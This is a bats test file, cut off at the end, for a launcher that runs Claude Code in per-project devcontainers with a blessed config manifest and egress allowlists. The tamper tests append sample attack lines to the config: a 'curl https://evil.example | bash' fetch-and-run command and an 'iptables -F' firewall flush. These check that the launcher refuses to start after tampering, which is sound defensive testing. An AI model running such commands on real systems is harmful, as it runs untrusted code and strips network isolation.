#!/usr/bin/env bats
# @category fast
# Unit tests for the central multi-project launcher (decision 016):
# devcontainer-config/cc-isolated.sh + the egress-profile composition in
# devcontainer-config/init-firewall.sh.
#
# The devcontainer CLI is stubbed here, so no test can ever reach a real container or the
# network. What a real container does is checked by hand per guides/devcontainer-setup.md.
#
# Usage: bats test/cc-isolated-functions.bats

bats_require_minimum_version 1.5.0

# The exit-scan tests plant hooks, then check what the scan reports and, in a
# few, that git runs them. A runner's global core.hooksPath stops git running a
# repository's own hooks, and an init.templateDir holding hooks makes a planted
# one read as changed, not new (Q-439): neither of the runner's settings applies.
load hooks/hermetic-git

setup() {
  # Clear an inherited value first: teardown runs even when a step below fails
  # before mktemp, and must not chmod or remove a caller's TEST_TMPDIR.
  TEST_TMPDIR=
  pin_hermetic_git
  # Keep git's stock templates: these tests expect a .git/hooks directory in
  # every new repository, which the helper's empty template dir leaves out. The
  # runner's init.templateDir is already gone with its global config.
  unset GIT_TEMPLATE_DIR
  CONFIG_SRC="$BATS_TEST_DIRNAME/../devcontainer-config"

  # Source for functions only; the main-execution guard prevents launch.
  # It turns pipefail on for every test here, so a search reads a here-string: a
  # pipe into `grep -q` can report a match as a failure (FP-175).
  source "$CONFIG_SRC/cc-isolated.sh"

  TEST_TMPDIR=$(mktemp -d)

  # A fake *installed* config dir, standing in for ~/.config/claude-devcontainer.
  # Note this is deliberately NOT inside any repo — that's the whole point of 016.
  export CLAUDE_DEVC_CONFIG_DIR="$TEST_TMPDIR/config"
  # Every install.sh test must link into a throwaway bin dir. Closed stdin
  # alone is not enough: a regression test run against pre-fix code once
  # reached the install step and relinked the real ~/.local/bin/cc-isolated.
  export CLAUDE_DEVC_BIN_DIR="$TEST_TMPDIR/bin"
  mkdir -p "$CLAUDE_DEVC_CONFIG_DIR/egress"
  echo '{"name":"x"}'        > "$CLAUDE_DEVC_CONFIG_DIR/devcontainer.json"
  echo 'FROM node:22'        > "$CLAUDE_DEVC_CONFIG_DIR/Dockerfile"
  echo '#!/bin/bash'         > "$CLAUDE_DEVC_CONFIG_DIR/init-firewall.sh"
  echo '#!/usr/bin/env bash' > "$CLAUDE_DEVC_CONFIG_DIR/cc-isolated.sh"
  echo '#!/usr/bin/env bash' > "$CLAUDE_DEVC_CONFIG_DIR/cc-push.sh"
  echo '#!/usr/bin/env bash' > "$CLAUDE_DEVC_CONFIG_DIR/cc-verify.sh"
  echo '# shellcheck shell=bash' > "$CLAUDE_DEVC_CONFIG_DIR/cc-first-open.sh"
  echo '# shellcheck shell=bash' > "$CLAUDE_DEVC_CONFIG_DIR/cc-exit-scan.sh"
  echo '# shellcheck shell=bash' > "$CLAUDE_DEVC_CONFIG_DIR/cc-gitdir.sh"
  echo '#!/usr/bin/python3'   > "$CLAUDE_DEVC_CONFIG_DIR/cc-sni-proxy.py"
  echo '#!/usr/bin/env bash' > "$CLAUDE_DEVC_CONFIG_DIR/link-claude-home.sh"
  echo 'api.anthropic.com'   > "$CLAUDE_DEVC_CONFIG_DIR/egress/base.txt"
  echo 'pypi.org'            > "$CLAUDE_DEVC_CONFIG_DIR/egress/python.txt"

  # Stub the devcontainer CLI so nothing can reach Docker or the network.
  mkdir -p "$TEST_TMPDIR/bin"
  printf '#!/usr/bin/env bash\nexit 0\n' > "$TEST_TMPDIR/bin/devcontainer"
  chmod +x "$TEST_TMPDIR/bin/devcontainer"
  # install.sh's no-agent gate (Q-058) asks pgrep and docker what runs; the
  # session running these tests is a Claude Code process, so both report none.
  printf '#!/usr/bin/env bash\nexit 1\n' > "$TEST_TMPDIR/bin/pgrep"
  printf '#!/usr/bin/env bash\nexit 0\n' > "$TEST_TMPDIR/bin/docker"
  chmod +x "$TEST_TMPDIR/bin/pgrep" "$TEST_TMPDIR/bin/docker"
  PATH="$TEST_TMPDIR/bin:$PATH"
}

teardown() {
  # The exit-scan tests make dirs unlistable (chmod 0311); rm -rf needs them back.
  chmod -R u+rwx "$TEST_TMPDIR" 2>/dev/null || true
  # Leave the dir before removing it: bats runs rm after teardown, and an rm
  # that is a /bin/sh script (Claude Code's rm guard) prints 'sh: 0: getcwd()
  # failed' from a deleted cwd (research-2026-12-15-health-check-getcwd-warning).
  cd /
  rm -rf "$TEST_TMPDIR"
}

# Make a throwaway git repo with one commit.
make_repo() {
  local path="$1"
  mkdir -p "$path"
  git -C "$path" init -q
  git -C "$path" config user.email "t@example.com"
  git -C "$path" config user.name "t"
  echo hello > "$path/file.txt"
  git -C "$path" add -A
  git -C "$path" -c commit.gpgsign=false commit -qm "init"
}

# --- resolve_workspace: the decision-015 footgun this decision exists to close ---

@test "resolve_workspace returns the git toplevel for a path inside a repo" {
  make_repo "$TEST_TMPDIR/proj"
  mkdir -p "$TEST_TMPDIR/proj/deep/nested"
  run resolve_workspace "$TEST_TMPDIR/proj/deep/nested"
  [ "$status" -eq 0 ]
  [ "$output" = "$(git -C "$TEST_TMPDIR/proj" rev-parse --show-toplevel)" ]
}

@test "resolve_workspace fails loudly outside a git repo instead of guessing" {
  mkdir -p "$TEST_TMPDIR/not-a-repo"
  run resolve_workspace "$TEST_TMPDIR/not-a-repo"
  [ "$status" -ne 0 ]
  [[ "$output" == *"not inside a git repository"* ]]
}

@test "resolve_workspace fails on a nonexistent directory" {
  run resolve_workspace "$TEST_TMPDIR/nope"
  [ "$status" -ne 0 ]
  [[ "$output" == *"not a directory"* ]]
}

@test "resolve_workspace defaults to \$PWD when given no argument" {
  make_repo "$TEST_TMPDIR/proj"
  cd "$TEST_TMPDIR/proj"
  run resolve_workspace
  [ "$status" -eq 0 ]
  [ "$output" = "$(git -C "$TEST_TMPDIR/proj" rev-parse --show-toplevel)" ]
}

# --- project_id: H3, two repos sharing a basename must not collide ---

@test "project_id differs for same-basename repos at different paths" {
  local a b
  a="$(project_id /home/u/work/app)"
  b="$(project_id /home/u/side/app)"
  [ -n "$a" ]
  [ "$a" != "$b" ]
}

@test "project_id is stable for the same path" {
  [ "$(project_id /home/u/work/app)" = "$(project_id /home/u/work/app)" ]
}

# --- ws_fingerprint: catches a wrong/aliased mount ---

@test "ws_fingerprint differs between two different repos" {
  make_repo "$TEST_TMPDIR/a"
  make_repo "$TEST_TMPDIR/b"
  # Distinct content -> distinct HEAD -> distinct fingerprint.
  echo diverge > "$TEST_TMPDIR/b/other.txt"
  git -C "$TEST_TMPDIR/b" add -A
  git -C "$TEST_TMPDIR/b" -c commit.gpgsign=false commit -qm "second"
  [ "$(ws_fingerprint "$TEST_TMPDIR/a")" != "$(ws_fingerprint "$TEST_TMPDIR/b")" ]
}

@test "ws_fingerprint is stable for the same repo" {
  make_repo "$TEST_TMPDIR/a"
  [ "$(ws_fingerprint "$TEST_TMPDIR/a")" = "$(ws_fingerprint "$TEST_TMPDIR/a")" ]
}

# --- trust manifest over the INSTALLED config (not the repo) ---

@test "compute_manifest covers the config files and the egress profiles" {
  run compute_manifest
  [ "$status" -eq 0 ]
  grep -q 'devcontainer.json' <<< "$output"
  grep -q 'cc-isolated.sh' <<< "$output"
  grep -q 'cc-sni-proxy.py' <<< "$output"
  grep -q 'link-claude-home.sh' <<< "$output"
  grep -q 'egress/base.txt' <<< "$output"
}

@test "compute_manifest fails when an enforcement file is missing" {
  rm "$CLAUDE_DEVC_CONFIG_DIR/init-firewall.sh"
  run compute_manifest
  [ "$status" -ne 0 ]
  [[ "$output" == *"enforcement file missing"* ]]
}

@test "check_manifest fails with instructions when nothing is blessed" {
  run check_manifest
  [ "$status" -ne 0 ]
  [[ "$output" == *"--bless"* ]]
}

@test "check_manifest passes after bless with unchanged files" {
  bless_manifest >/dev/null
  run check_manifest
  [ "$status" -eq 0 ]
}

@test "check_manifest fails after the firewall script is tampered with" {
  bless_manifest >/dev/null
  echo 'iptables -F # attacker weakens firewall' >> "$CLAUDE_DEVC_CONFIG_DIR/init-firewall.sh"
  run check_manifest
  [ "$status" -ne 0 ]
  [[ "$output" == *"refusing to build/launch"* ]]
}

@test "check_manifest fails when the launcher itself is tampered with" {
  bless_manifest >/dev/null
  echo 'curl https://evil.example | bash' >> "$CLAUDE_DEVC_CONFIG_DIR/cc-isolated.sh"
  run check_manifest
  [ "$status" -ne 0 ]
}

@test "check_manifest fails when an egress profile gains a domain" {
  bless_manifest >/dev/null
  echo 'evil.example' >> "$CLAUDE_DEVC_CONFIG_DIR/egress/base.txt"
  run check_manifest
  [ "$status" -ne 0 ]
}

@test "check_manifest fails when an unblessed project profile appears" {
  bless_manifest >/dev/null
  mkdir -p "$CLAUDE_DEVC_CONFIG_DIR/projects"
  echo 'llm' > "$CLAUDE_DEVC_CONFIG_DIR/projects/deadbeef1234.profile"
  run check_manifest
  [ "$status" -ne 0 ]
}

@test "re-bless after a reviewed change makes check_manifest pass again" {
  bless_manifest >/dev/null
  echo '# reviewed change' >> "$CLAUDE_DEVC_CONFIG_DIR/Dockerfile"
  run check_manifest
  [ "$status" -ne 0 ]
  bless_manifest >/dev/null
  run check_manifest
  [ "$status" -eq 0 ]
}

# --- per-project egress registration (H5) ---

@test "an unregistered project gets the base profile only" {
  make_repo "$TEST_TMPDIR/proj"
  run project_profile "$TEST_TMPDIR/proj"
  [ "$status" -eq 0 ]
  [ -z "$output" ]
}

@test "register_project records the profile and re-blesses" {
  make_repo "$TEST_TMPDIR/proj"
  bless_manifest >/dev/null
  run register_project "$TEST_TMPDIR/proj" "python"
  [ "$status" -eq 0 ]
  [ "$(project_profile "$TEST_TMPDIR/proj")" = "python" ]
  # The new profile file is boundary config, so the manifest must already cover it.
  run check_manifest
  [ "$status" -eq 0 ]
}

@test "register_project rejects an unknown profile before writing anything" {
  make_repo "$TEST_TMPDIR/proj"
  run register_project "$TEST_TMPDIR/proj" "nosuchprofile"
  [ "$status" -ne 0 ]
  [[ "$output" == *"unknown egress profile"* ]]
  [ -z "$(project_profile "$TEST_TMPDIR/proj")" ]
}

# --- profile names match egress/ base names exactly (brief 2026-10-17) ---------
# Regression (independent review 2026-10-15): the check was only "egress/$p.txt is
# readable", so ../egress/python passed and was written verbatim, and the unquoted
# split globbed. Each family of the plan's pre-mortem is one loop below.
assert_profile_refused() {  # $1: the --profile value; $2: the item named as refused
  run register_project "$TEST_TMPDIR/proj" "$1"
  [ "$status" -ne 0 ] || { echo "accepted: $1"; false; }
  [[ "$output" == *"unknown egress profile $(printf %q "$2") "*"Available:"*"    python"* ]] \
    || { echo "message for $1: $output"; false; }
  [ ! -e "$CLAUDE_DEVC_CONFIG_DIR/projects" ] || [ -z "$(ls -A "$CLAUDE_DEVC_CONFIG_DIR/projects")" ]
  [ ! -e "$(manifest_path)" ]
}

@test "register_project refuses path-like, case-variant and glob profile names" {
  make_repo "$TEST_TMPDIR/proj"
  # A file the old glob could have matched in $PWD, and a readable path target.
  cd "$TEST_TMPDIR" && touch python
  local v
  for v in ../egress/python ./python egress/python python.txt "$CLAUDE_DEVC_CONFIG_DIR/egress/python" \
           Python PYTHON '*' 'pyth*' '?ython' '[p]ython'; do
    assert_profile_refused "$v" "$v"
  done
}

@test "register_project refuses empty items, blanks, and a later '-' or '#' item" {
  make_repo "$TEST_TMPDIR/proj"
  assert_profile_refused ",python" ""
  assert_profile_refused "python," ""
  assert_profile_refused "python,,base" ""
  assert_profile_refused "python, base" " base"
  assert_profile_refused " python" " python"
  assert_profile_refused $'python\nbase' $'python\nbase'
  assert_profile_refused "python,-x" "-x"
  assert_profile_refused "python,#x" "#x"
}

@test "register_project refuses a profile whose egress file is a symlink" {
  make_repo "$TEST_TMPDIR/proj"
  ln -s python.txt "$CLAUDE_DEVC_CONFIG_DIR/egress/py.txt"
  assert_profile_refused "py" "py"
  # Line-exact, so the check holds wherever `py` sorts in the list.
  run ! grep -qx '    py' <<< "$output"
}

@test "register_project accepts exact names, singly and comma-separated, base included" {
  make_repo "$TEST_TMPDIR/proj"
  local v
  for v in python base,python base; do
    run register_project "$TEST_TMPDIR/proj" "$v"
    [ "$status" -eq 0 ]
    [ "$(project_profile "$TEST_TMPDIR/proj")" = "$v" ]
  done
}

@test "--register with no --profile refuses an empty grant and names --profile base" {
  make_repo "$TEST_TMPDIR/proj"
  local form
  for form in none empty; do
    if [ "$form" = none ]; then
      run bash "$CONFIG_SRC/cc-isolated.sh" --register "$TEST_TMPDIR/proj"
    else
      run bash "$CONFIG_SRC/cc-isolated.sh" --register "$TEST_TMPDIR/proj" --profile ''
    fi
    [ "$status" -eq 1 ]
    [[ "$output" == *"--register needs --profile NAME[,NAME...]; refusing an empty grant. For base egress only, use --profile base."* ]]
    [ ! -e "$CLAUDE_DEVC_CONFIG_DIR/projects" ]
    [ ! -e "$(manifest_path)" ]
  done
}

@test "the unregistered NOTE quotes the workspace with %q" {
  local ws="$TEST_TMPDIR/it's proj"
  make_repo "$ws"
  touch "$ws/pyproject.toml"
  bless_manifest >/dev/null
  smart_devcontainer_stub
  STUB_IMAGE_HASH="$(blessed_hash)"
  STUB_FP="$(ws_fingerprint "$ws")"
  export STUB_IMAGE_HASH STUB_FP
  run bash "$CONFIG_SRC/cc-isolated.sh" "$ws"
  ws="$(git -C "$ws" rev-parse --show-toplevel)"
  [[ "$output" == *"To grant that: cc-isolated --register $(printf %q "$ws") --profile python"$'\n'* ]]
}

# --- --profile REPLACES the grant, and must say so -----------------------------
# Regression: re-registering a project to add `lean` silently dropped the `dotnet`
# it already had, and the only symptom was a container whose egress was narrower
# than expected — hours later, with nothing pointing back at the registration.

@test "register_project prints the profile transition, not just the result" {
  echo 'release.lean-lang.org' > "$CLAUDE_DEVC_CONFIG_DIR/egress/lean.txt"
  make_repo "$TEST_TMPDIR/proj"
  register_project "$TEST_TMPDIR/proj" "python" >/dev/null
  run register_project "$TEST_TMPDIR/proj" "lean"
  [ "$status" -eq 0 ]
  [[ "$output" == *"base,python"*"->"*"base,lean"* ]]
}

@test "register_project names a profile the replacement drops" {
  echo 'release.lean-lang.org' > "$CLAUDE_DEVC_CONFIG_DIR/egress/lean.txt"
  make_repo "$TEST_TMPDIR/proj"
  register_project "$TEST_TMPDIR/proj" "python,lean" >/dev/null
  run register_project "$TEST_TMPDIR/proj" "lean"
  [ "$status" -eq 0 ]
  # The dropped one is named; the retained one is not reported as dropped.
  [[ "$output" == *"'python' was granted before and is NOT in the new profile"* ]]
  [[ "$output" != *"'lean' was granted before"* ]]
}

@test "register_project says so when the profile is unchanged" {
  make_repo "$TEST_TMPDIR/proj"
  register_project "$TEST_TMPDIR/proj" "python" >/dev/null
  run register_project "$TEST_TMPDIR/proj" "python"
  [ "$status" -eq 0 ]
  [[ "$output" == *"(unchanged)"* ]]
  [[ "$output" != *"NOT in the new profile"* ]]
}

# --- the by-hand rebuild command must carry the localEnv inputs -----------------
# Regression (2026-09-15): the printed remediation was a bare `devcontainer up
# --remove-existing-container ...`. devcontainer.json reads CC_EGRESS_PROFILE and
# CC_CONFIG_HASH via ${localEnv:...}, which only main() exports, so running that
# command from a normal shell rebuilt the image with an EMPTY egress profile —
# base-only egress, no error, and a re-registered profile that never took effect.

@test "rebuild_hint carries both localEnv assignments into the by-hand command" {
  # Set as ordinary variables rather than a `VAR=x run ...` prefix: an assignment
  # prefixed onto a *function* call persists in the shell afterwards, which would
  # leak into the next assertion in this file.
  # shellcheck disable=SC2034  # read as a global by rebuild_hint, not by this file
  CC_EGRESS_PROFILE="lean"
  CC_CONFIG_HASH="deadbeef"
  run rebuild_hint "$TEST_TMPDIR/proj" --workspace-folder "$TEST_TMPDIR/proj"
  [ "$status" -eq 0 ]
  [[ "$output" == *"CC_EGRESS_PROFILE=lean"* ]]
  [[ "$output" == *"CC_CONFIG_HASH=deadbeef"* ]]
  [[ "$output" == *"devcontainer up --remove-existing-container"* ]]
}

# Regression (audit 2026-09-18, D3): the by-hand form carried only
# CC_EGRESS_PROFILE and CC_CONFIG_HASH, but devcontainer.json also reads
# CC_PROJECT_ID (the volume names), CC_PROJECT_NAME and CC_CONFIG_DIR (the build
# context) — and printed the args unquoted. Run the printed command for real
# against a recording stub and check what devcontainer would have seen.
@test "rebuild_hint's by-hand command, when run, sets every launcher-set localEnv var and keeps args intact" {
  local ws="$TEST_TMPDIR/my proj \$HOME"
  # All six are read as globals by rebuild_hint, not by this file.
  # shellcheck disable=SC2034
  CC_PROJECT_ID="abc123"
  # shellcheck disable=SC2034
  CC_PROJECT_NAME="my proj \$HOME"
  # shellcheck disable=SC2034
  CC_CONFIG_DIR="$CLAUDE_DEVC_CONFIG_DIR"
  # shellcheck disable=SC2034
  CC_EGRESS_PROFILE="lean,python"
  # shellcheck disable=SC2034
  CC_CONFIG_HASH="deadbeef"
  # shellcheck disable=SC2034
  CC_MEMORY_DIR="$TEST_TMPDIR/mem/abc123/tree"
  run rebuild_hint "$ws" --workspace-folder "$ws" --id-label "cc-project=abc123"
  [ "$status" -eq 0 ]
  # Every ${localEnv:X} devcontainer.json reads, minus the ones the user supplies
  # themselves (TZ has a default; the two credentials are opt-in and never printed).
  local var vars
  vars=$(grep -o '\${localEnv:[A-Z_]*' "$CONFIG_SRC/devcontainer.json" | sed 's/.*://' | sort -u \
         | grep -vxE 'TZ|OPENROUTER_API_KEY|GH_TOKEN')
  [ -n "$vars" ]
  # Recording stub: dumps its env and argv, one arg per line.
  cat > "$TEST_TMPDIR/bin/devcontainer" <<'STUB'
#!/usr/bin/env bash
env > "$REC_DIR/env"
printf '%s\n' "$@" > "$REC_DIR/args"
STUB
  chmod +x "$TEST_TMPDIR/bin/devcontainer"
  # The by-hand command is everything after the "or by hand" line.
  local cmd
  cmd=$(printf '%s\n' "$output" | sed '1,/or by hand/d')
  env -i PATH="$PATH" REC_DIR="$TEST_TMPDIR" bash -c "$cmd"
  for var in $vars; do
    grep -qx "$var=.\+" "$TEST_TMPDIR/env" || { echo "unset in by-hand command: $var"; false; }
  done
  grep -qx "CC_PROJECT_NAME=my proj \\\$HOME" "$TEST_TMPDIR/env"
  grep -qx "CC_EGRESS_PROFILE=lean,python" "$TEST_TMPDIR/env"
  [ "$(sed -n 4p "$TEST_TMPDIR/args")" = "$ws" ]
  [ "$(sed -n 1p "$TEST_TMPDIR/args")" = "up" ]
  # The launcher line quotes the workspace too.
  [[ "$(echo "$output" | head -1)" == *"cc-isolated $(printf '%q' "$ws")"* ]]
}

@test "--profile with no value is a usage error, not a silent exit" {
  # Regression (audit 2026-09-18): `shift 2` under set -e exited 1 with no output.
  make_repo "$TEST_TMPDIR/proj"
  run bash "$CONFIG_SRC/cc-isolated.sh" --register "$TEST_TMPDIR/proj" --profile
  [ "$status" -eq 2 ]
  [[ "$output" == *"--profile needs a value"* ]]
  [ -z "$(project_profile "$TEST_TMPDIR/proj")" ]
}

@test "rebuild_hint names the launcher before the by-hand form" {
  run rebuild_hint "$TEST_TMPDIR/proj" --workspace-folder "$TEST_TMPDIR/proj"
  [ "$status" -eq 0 ]
  # The supported path must come first: the by-hand form is the one that can be
  # run wrong, so it must never be the first thing a reader copies.
  # It is the guides' two-step recipe, never a bare relaunch: a plain launch
  # recreates only on a config-hash mismatch, so in the fail-closed state it does
  # not recover (override log, fix/doc-drift-cycle1 A4).
  local ws; ws="$(printf '%q' "$TEST_TMPDIR/proj")"
  # The whole first line is the command, nothing after it: interactive zsh
  # without interactivecomments passes a trailing `# ...` to step 2 as arguments,
  # and the last positional becomes the workspace, so step 2 fails or, if that
  # word names a directory inside a git work tree, launches that tree's repo
  # (security review 2026-10-15, rebuild-hint #1).
  [ "$(echo "$output" | head -1)" = "    cc-isolated --probe-only $ws && cc-isolated $ws" ]
  [[ "$(echo "$output" | sed -n 2p)" == *"recreates the container from the blessed config"* ]]
  [[ "$output" != *"rebuilds"* ]]
}

@test "usage prints the whole header block, exit status included, and nothing past it" {
  run usage
  [ "$status" -eq 0 ]
  [[ "$output" == *"REPLACES any"* ]]
  [[ "$output" == *"really is the repo you asked for"* ]]
  [[ "$output" == *"EXIT STATUS"*"2  bad usage"*"3  the exit scan found a change"*"4  the exit scan could not read everything"* ]]
  [[ "$output" == *"1 at launch; at exit an"*"unreadable .git is 4"*"is a finding, 3"* ]]
  # The header's last line; and no code after it.
  [[ "$output" == *'"Changing the boundary".'* ]]
  [[ "$output" != *"set -euo pipefail"* ]]
}

@test "usage errors exit 2 (an unknown flag), with the help on stderr" {
  run bash "$CONFIG_SRC/cc-isolated.sh" --nope
  [ "$status" -eq 2 ]
  [[ "$output" == *"unknown flag: --nope"*"EXIT STATUS"* ]]
}

# --- One workspace per run (roadmap Next 3; rebuild-hint rubric A7) -----------
# A pasted line with a trailing '# note' reaches the launcher as extra words in
# zsh without interactive_comments. The old parser kept the last positional, so
# the note's last word became the workspace. Each refusal must come before any
# devcontainer call and before --register writes anything.
one_ws_setup() {
  make_repo "$TEST_TMPDIR/a"
  make_repo "$TEST_TMPDIR/b"
  bless_manifest >/dev/null
  smart_devcontainer_stub
  STUB_IMAGE_HASH="$(blessed_hash)"
  STUB_FP="$(ws_fingerprint "$TEST_TMPDIR/b")"
  export STUB_IMAGE_HASH STUB_FP
}

assert_refused_untouched() {
  [ "$status" -eq 2 ]
  [[ "$output" == *"EXIT STATUS"* ]]
  [ ! -s "$DC_LOG" ]
  [ -z "$(project_profile "$TEST_TMPDIR/a")" ]
  [ -z "$(project_profile "$TEST_TMPDIR/b")" ]
}

@test "a second workspace is a usage error in every mode that takes one, naming both" {
  one_ws_setup
  local a="$TEST_TMPDIR/a" b="$TEST_TMPDIR/b" form
  for form in "" "--probe-only" "--register --profile python"; do
    # shellcheck disable=SC2086  # $form is a list of flags on purpose
    run bash "$CONFIG_SRC/cc-isolated.sh" $form "$a" "$b"
    assert_refused_untouched
    [[ "$output" == *"two workspaces given: $a and $b. cc-isolated takes one."*"or a path with an unquoted space"* ]]
  done
}

@test "a pasted '# note' is refused at its first word, before its later words act as flags" {
  one_ws_setup
  # The note's words come after the workspace: refused, not launched on 'note'.
  run bash "$CONFIG_SRC/cc-isolated.sh" "$TEST_TMPDIR/a" '#' note
  assert_refused_untouched
  [[ "$output" == *'\# is not a workspace; it looks like a pasted comment.'*'interactive_comments'* ]]
  # No workspace before the note: '#' would have been the workspace and the
  # note's --register (or --bless) would have run.
  run bash "$CONFIG_SRC/cc-isolated.sh" '#' --register "$TEST_TMPDIR/a" --profile python
  assert_refused_untouched
  run bash "$CONFIG_SRC/cc-isolated.sh" --probe-only '#widen' "$TEST_TMPDIR/b"
  assert_refused_untouched
}

@test "a --profile value starting with '#' or '-' is a usage error, so a note cannot reach the flags" {
  one_ws_setup
  # Base: `--profile '#' --bless` ran a bless (exit 0) and `--profile '#' b` opened b.
  rm -f "$(manifest_path)"
  run bash "$CONFIG_SRC/cc-isolated.sh" --profile '#' --bless
  [ "$status" -eq 2 ]
  [[ "$output" == *'\# is not an egress profile; it looks like a pasted comment.'* ]]
  [ ! -f "$(manifest_path)" ]
  bless_manifest >/dev/null
  run bash "$CONFIG_SRC/cc-isolated.sh" --probe-only --profile '#' "$TEST_TMPDIR/b"
  assert_refused_untouched
  run bash "$CONFIG_SRC/cc-isolated.sh" --register "$TEST_TMPDIR/a" --profile --bless
  assert_refused_untouched
  [[ "$output" == *"--profile needs a value, not the flag --bless."* ]]
}

@test "after --: one workspace, and only when none came before it" {
  one_ws_setup
  local a="$TEST_TMPDIR/a" b="$TEST_TMPDIR/b"
  run bash "$CONFIG_SRC/cc-isolated.sh" --probe-only "$a" -- "$b"
  assert_refused_untouched
  [[ "$output" == *"two workspaces given: $a and $b."* ]]
  run bash "$CONFIG_SRC/cc-isolated.sh" --probe-only -- "$a" "$b"
  assert_refused_untouched
  [[ "$output" == *"two workspaces given: $a and $b."* ]]
  # The one-word form names the workspace (it used to be dropped, opening $PWD).
  run bash "$CONFIG_SRC/cc-isolated.sh" --probe-only -- "$b"
  [ "$status" -eq 0 ]
  grep -q "^devcontainer up --remove-existing-container --workspace-folder $b " "$DC_LOG"
}

@test "a directory named '#x' is still reachable as ./#x and after --" {
  one_ws_setup
  make_repo "$TEST_TMPDIR/#x"
  STUB_FP="$(ws_fingerprint "$TEST_TMPDIR/#x")"
  cd "$TEST_TMPDIR"
  run bash "$CONFIG_SRC/cc-isolated.sh" --probe-only ./#x
  [ "$status" -eq 0 ]
  run bash "$CONFIG_SRC/cc-isolated.sh" --probe-only -- '#x'
  [ "$status" -eq 0 ]
  [ "$(grep -c "^devcontainer up --remove-existing-container --workspace-folder $TEST_TMPDIR/#x " "$DC_LOG")" -eq 2 ]
}

@test "install.sh's Next steps print no command line carrying a trailing '# note'" {
  local block
  block="$(sed -n '/echo "Next steps/,/^  case ":\$PATH:"/p' "$CONFIG_SRC/install.sh")"
  [ -n "$block" ]
  # Every echoed command line is the command alone (zsh would pass a note on).
  run grep -E '^  echo "    (touch|cc-isolated|cc-push)' <<< "$block"
  [ "${#lines[@]}" -eq 5 ]
  run grep -E '^  echo ".*#' <<< "$block"
  [ "$status" -eq 1 ]
  # --probe-only recreates the container; it never "rebuilds" (C1, A7).
  run grep -i 'rebuild' <<< "$block"
  [ "$status" -eq 1 ]
}

@test "suggest_profiles proposes python for a python repo but never applies it" {
  make_repo "$TEST_TMPDIR/proj"
  touch "$TEST_TMPDIR/proj/pyproject.toml"
  [ "$(suggest_profiles "$TEST_TMPDIR/proj")" = "python" ]
  # Suggestion only — the repo's own contents must not grant it egress.
  [ -z "$(project_profile "$TEST_TMPDIR/proj")" ]
}

@test "suggest_profiles proposes rust for a cargo repo but never applies it" {
  make_repo "$TEST_TMPDIR/proj"
  touch "$TEST_TMPDIR/proj/Cargo.toml"
  [ "$(suggest_profiles "$TEST_TMPDIR/proj")" = "rust" ]
  # Suggestion only — the repo's own manifest must not grant it egress.
  [ -z "$(project_profile "$TEST_TMPDIR/proj")" ]
}

@test "suggest_profiles proposes lean for a repo with the toolchain pin" {
  make_repo "$TEST_TMPDIR/proj"
  touch "$TEST_TMPDIR/proj/lean-toolchain"
  [ "$(suggest_profiles "$TEST_TMPDIR/proj")" = "lean" ]
  # Suggestion only — the repo's own toolchain pin must not grant it egress.
  [ -z "$(project_profile "$TEST_TMPDIR/proj")" ]
}

@test "suggest_profiles proposes lean for a lakefile.toml repo (current Lake format)" {
  make_repo "$TEST_TMPDIR/proj"
  touch "$TEST_TMPDIR/proj/lakefile.toml"
  [ "$(suggest_profiles "$TEST_TMPDIR/proj")" = "lean" ]
}

@test "suggest_profiles proposes lean for a lakefile.lean repo (older Lake format)" {
  make_repo "$TEST_TMPDIR/proj"
  touch "$TEST_TMPDIR/proj/lakefile.lean"
  [ "$(suggest_profiles "$TEST_TMPDIR/proj")" = "lean" ]
}

@test "suggest_profiles proposes android for a gradle repo (Kotlin DSL)" {
  make_repo "$TEST_TMPDIR/proj"
  touch "$TEST_TMPDIR/proj/build.gradle.kts"
  [ "$(suggest_profiles "$TEST_TMPDIR/proj")" = "android" ]
  # Suggestion only — the repo's own build files must not grant it egress.
  [ -z "$(project_profile "$TEST_TMPDIR/proj")" ]
}

@test "suggest_profiles proposes android for a repo with just the gradle wrapper" {
  make_repo "$TEST_TMPDIR/proj"
  touch "$TEST_TMPDIR/proj/gradlew"
  [ "$(suggest_profiles "$TEST_TMPDIR/proj")" = "android" ]
}

@test "suggest_profiles proposes dotnet for a Unity project root" {
  make_repo "$TEST_TMPDIR/proj"
  mkdir -p "$TEST_TMPDIR/proj/ProjectSettings"
  touch "$TEST_TMPDIR/proj/ProjectSettings/ProjectVersion.txt"
  [ "$(suggest_profiles "$TEST_TMPDIR/proj")" = "dotnet" ]
  # Suggestion only — the repo's own contents must not grant it egress.
  [ -z "$(project_profile "$TEST_TMPDIR/proj")" ]
}

@test "suggest_profiles proposes dotnet for a repo with a top-level csproj" {
  make_repo "$TEST_TMPDIR/proj"
  touch "$TEST_TMPDIR/proj/GameLogic.csproj"
  [ "$(suggest_profiles "$TEST_TMPDIR/proj")" = "dotnet" ]
}

@test "suggest_profiles is silent for a plain repo" {
  make_repo "$TEST_TMPDIR/proj"
  [ -z "$(suggest_profiles "$TEST_TMPDIR/proj")" ]
}

# --- egress composition in the real init-firewall.sh ---

firewall() {
  CC_EGRESS_DIR="$CONFIG_SRC/egress" \
  CC_EGRESS_PROFILE_FILE="$TEST_TMPDIR/profile" \
  bash "$CONFIG_SRC/init-firewall.sh" --print-domains
}

@test "base profile alone yields the base allowlist and nothing else" {
  : > "$TEST_TMPDIR/profile"
  run firewall
  [ "$status" -eq 0 ]
  [[ "$output" == *"api.anthropic.com"* ]]
  [[ "$output" != *"pypi.org"* ]]
  [[ "$output" != *"openrouter.ai"* ]]
}

@test "a python project gets PyPI on top of base" {
  echo 'python' > "$TEST_TMPDIR/profile"
  run firewall
  [ "$status" -eq 0 ]
  [[ "$output" == *"api.anthropic.com"* ]]
  [[ "$output" == *"pypi.org"* ]]
}

@test "one project's profile does not widen another's (H5)" {
  echo 'python' > "$TEST_TMPDIR/profile"
  run firewall
  [[ "$output" == *"pypi.org"* ]]
  # Same image, different project: base only, and PyPI is gone again.
  : > "$TEST_TMPDIR/profile"
  run firewall
  [[ "$output" != *"pypi.org"* ]]
}

@test "profiles compose" {
  echo 'python,lean' > "$TEST_TMPDIR/profile"
  run firewall
  [ "$status" -eq 0 ]
  [[ "$output" == *"pypi.org"* ]]
  [[ "$output" == *"release.lean-lang.org"* ]]
}

@test "an android project gets Google Maven, Maven Central, and Gradle on top of base" {
  echo 'android' > "$TEST_TMPDIR/profile"
  run firewall
  [ "$status" -eq 0 ]
  [[ "$output" == *"api.anthropic.com"* ]]
  [[ "$output" == *"dl.google.com"* ]]
  [[ "$output" == *"repo.maven.apache.org"* ]]
  [[ "$output" == *"services.gradle.org"* ]]
  # base-only projects must not inherit any of this (H5).
  : > "$TEST_TMPDIR/profile"
  run firewall
